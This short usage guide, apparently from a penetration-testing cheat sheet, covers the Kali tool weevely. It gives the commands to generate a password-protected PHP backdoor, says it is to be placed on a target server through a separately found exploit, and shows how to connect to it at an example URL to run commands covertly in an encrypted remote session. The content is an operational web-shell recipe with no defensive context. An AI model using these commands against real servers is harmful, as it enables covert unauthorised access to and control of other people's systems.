## Usage:
This is a covert kali tool to get a discrete session on a server using a php backdoor.
* Generate backdoor:
  * Command format: weevely generate [Password] [filename].php
    * Ex: weevely generate wjenter wj-backdoor.php
* Once you have generated the backdoor you need to be able to get it onto the target server with some kind of exploit you find first.
* Enter backdoor:
  * Command format: weevely [URL to backdoor file] [Password]
    * Ex: weevely http://10.0.5.25/upload/wj-backdoor.php wjenter
* Command: id
* Now you can begin executing commands in an encrypted session.